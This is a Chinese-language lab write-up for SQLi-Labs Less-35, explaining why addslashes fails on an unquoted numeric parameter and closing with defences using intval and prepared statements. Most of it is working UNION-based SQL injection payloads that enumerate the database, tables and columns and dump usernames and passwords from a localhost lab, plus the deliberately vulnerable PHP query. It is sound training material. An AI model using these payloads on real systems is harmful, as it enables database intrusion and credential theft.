# SQLi-Labs Less-35 数字型（addslashes 无效） 通关笔记

> L35 有个很讽刺的标题：**"why care for addslashes()"**
>
> 因为——**它根本没用到引号，`addslashes` 完全没用。**

---

## 一、这题在干什么

| 项目 | 内容 |
| --- | --- |
| 靶场 | SQLi-Labs |
| 关卡 | Less-35 (why care for addslashes) |
| 地址 | `http://localhost/sqli-labs/Less-35/` |
| 参数 | GET `id` |
| 类型 | **数字型** |
| 防护 | `addslashes` + GBK（**但没用**） |

---

## 二、后台代码

```php
$id = check_addslashes($_GET['id']);
mysqli_query($con1, "SET NAMES gbk");
$sql = "SELECT * FROM users WHERE id=$id LIMIT 0,1";
```

**关键：`id=$id` —— 没有引号包裹。**

**`addslashes` 只处理引号，而这里根本不需要引号。**

---

## 三、我的解题步骤

### 步骤 1：直接 union

```
?id=-1 union select 1,0x41424344,3 -- 
```

**实测：页面出现 `ABCD`。**

**不需要 `%df`，不需要引号，什么都不用绕。**

### 步骤 2：加引号反而报错

```
?id=-1' union select 1,2,3 -- 
```

**实测：报语法错误。**

**因为数字型不需要引号，多写一个就破坏了语法。**

### 步骤 3：爆库

```
?id=-1 union select 1,database(),3 -- 
```

**返回：**

```
security
```

### 步骤 4：爆表

```
?id=-1 union select 1,group_concat(table_name),3
from information_schema.tables where table_schema=database() -- 
```

### 步骤 5：爆字段

**这里有个小坑：`table_name='users'` 里的引号会被 `addslashes` 转义。**

**用十六进制：**

```
?id=-1 union select 1,group_concat(column_name),3
from information_schema.columns where table_name=0x7573657273 -- 
```

### 步骤 6：爆数据

```
?id=-1 union select 1,group_concat(username,0x3a,password),3 from users -- 
```

---

## 四、原理分析

### 4.1 为什么 `addslashes` 在这里毫无意义

```php
$sql = "SELECT * FROM users WHERE id=$id LIMIT 0,1";
```

**`$id` 直接放在 SQL 里，没有引号。**

**`addslashes` 只转义 `'` `"` `\` 和 NUL。**

**而你这个位置根本不需要这些字符——数字、`union`、`select` 全都不受影响。**

### 4.2 这关的"教学点"

| 防护 | 实际场景 | 有效吗 |
| --- | --- | --- |
| `addslashes` | 字符型参数 | ⚠️ 有宽字节漏洞 |
| `addslashes` | **数字型参数** | ❌ **完全无效** |

**数字型注入根本不需要引号，转义自然也就没有作用。**

### 4.3 和 L32~L34 的关系

| 关卡 | 类型 | 需要 `%df` 吗 |
| --- | --- | --- |
| L32 | 字符型 | ✅ |
| L33 | 字符型 | ✅ |
| L34 | 字符型（POST） | ✅ |
| **L35** | **数字型** | ❌ **不需要** |

---

## 五、踩坑

### 坑 1：习惯性加引号

**数字型加 `'` 会报错。**

**先判断类型：加 `'` 报错、加 `')` 也不行、但 `--+` 单独正常 → 数字型。**

### 坑 2：爆字段时用了引号

**`table_name='users'` 会被 `addslashes` 转义。**

**用 `0x7573657273`。**

### 坑 3：以为还要 `%df`

**数字型不需要绕过引号，自然不需要 `%df`。**

---

## 六、防御

**这关说明了"转义"不能作为唯一防线。**

```php
// 数字型参数，正确做法是类型转换
$id = intval($_GET['id']);
$sql = "SELECT * FROM users WHERE id=$id LIMIT 0,1";

// 或者预编译
$stmt = $mysqli->prepare("SELECT * FROM users WHERE id=? LIMIT 0,1");
$stmt->bind_param('i', $id);
$stmt->execute();
```

**`intval("1 union select ...")` 会变成 `1`，注入失效。**

---

## 七、总结

| 要点 | 内容 |
| --- | --- |
| 类型 | **数字型** |
| 防护 | `addslashes`（无效） |
| payload | `-1 union select ...`（不用引号） |
| 坑 | 爆字段要用十六进制 |

**一句话**：

> **`addslashes` 只能防"引号导致的注入"。**
> **参数是数字型的时候，它一点用都没有。**

---

## 参考

- [sqli-labs GitHub](https://github.com/Audi-1/sqli-labs)
- [PHP: addslashes](https://www.php.net/manual/zh/function.addslashes.php)
